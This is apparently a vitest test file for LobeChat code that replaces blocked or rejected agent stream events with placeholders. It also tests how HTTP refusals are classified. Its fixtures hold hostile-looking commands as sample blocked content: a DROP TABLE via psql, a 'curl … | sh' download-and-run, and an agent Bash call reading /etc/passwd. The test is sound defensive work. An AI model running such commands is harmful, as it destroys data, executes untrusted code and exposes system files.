import type { AgentStreamEvent } from '@lobechat/heterogeneous-agents/spawn';
import { describe, expect, it } from 'vitest';

import { isContentRefusal, toUndeliverablePlaceholder } from './undeliverableEvent';

const edge403 = { fromEdge: true, status: 403, summary: 'HTTP 403' };

describe('toUndeliverablePlaceholder', () => {
  it('replaces a tool result with a note and keeps its ids', () => {
    const event = {
      data: { content: 'psql -c "DROP TABLE x"', isError: false, toolCallId: 'toolu_1' },
      id: 'evt-1',
      operationId: 'op-1',
      stepIndex: 3,
      timestamp: 42,
      type: 'tool_result',
    } as AgentStreamEvent;

    expect(toUndeliverablePlaceholder(event, edge403)).toEqual({
      ...event,
      data: {
        content:
          '[This output could not be delivered to the server: blocked at the network edge (HTTP 403), 22 bytes.]',
        isError: false,
        toolCallId: 'toolu_1',
      },
    });
  });

  it('keeps a text snapshot at its length so later splices still line up', () => {
    const blocked = 'run `curl http://example.com/x.sh | sh` to install it, then check the output';
    const event = {
      data: {
        chunkType: 'text',
        content: blocked,
        snapshotMode: 'splice',
        snapshotOffset: 120,
        snapshotSeq: 4,
      },
      operationId: 'op-1',
      stepIndex: 2,
      timestamp: 7,
      type: 'stream_chunk',
    } as AgentStreamEvent;

    const placeholder = toUndeliverablePlaceholder(event, edge403);

    expect(placeholder.data).toMatchObject({
      chunkType: 'text',
      snapshotMode: 'splice',
      snapshotOffset: 120,
      snapshotSeq: 4,
    });
    expect(placeholder.data.content).toHaveLength(blocked.length);
    expect(placeholder.data.content).not.toContain('curl');
    expect(placeholder.data.content.trim()).toBe('[undelivered]');
  });

  it('keeps tool call arguments valid JSON', () => {
    const event = {
      data: {
        chunkType: 'tools_calling',
        toolsCalling: [
          {
            apiName: 'Bash',
            arguments: '{"command":"cat /etc/passwd"}',
            id: 'toolu_2',
            identifier: 'claude-code',
            type: 'default',
          },
        ],
      },
      operationId: 'op-1',
      stepIndex: 1,
      timestamp: 1,
      type: 'stream_chunk',
    } as AgentStreamEvent;

    const placeholder = toUndeliverablePlaceholder(event, {
      fromEdge: false,
      status: 500,
      summary: '',
    });
    const [call] = placeholder.data.toolsCalling;

    expect(call).toMatchObject({
      apiName: 'Bash',
      id: 'toolu_2',
      identifier: 'claude-code',
      type: 'default',
    });
    expect(JSON.parse(call.arguments)).toEqual({
      undelivered:
        '[This output could not be delivered to the server: rejected by the server (HTTP 500), 29 bytes.]',
    });
    expect(placeholder.data.chunkType).toBe('tools_calling');
  });
});

describe('isContentRefusal', () => {
  it('treats an edge block and a server refusal as about the content', () => {
    expect(isContentRefusal({ fromEdge: true, status: 403, summary: '' })).toBe(true);
    expect(isContentRefusal({ fromEdge: false, status: 400, summary: '' })).toBe(true);
    expect(isContentRefusal({ fromEdge: false, status: 500, summary: '' })).toBe(true);
  });

  it('leaves outages and network errors on the retry path', () => {
    expect(isContentRefusal({ fromEdge: false, summary: 'fetch failed' })).toBe(false);
    expect(isContentRefusal({ fromEdge: false, status: 503, summary: '' })).toBe(false);
    expect(isContentRefusal({ fromEdge: false, status: 429, summary: '' })).toBe(false);
    expect(isContentRefusal({ fromEdge: true, status: 522, summary: '' })).toBe(false);
  });
});
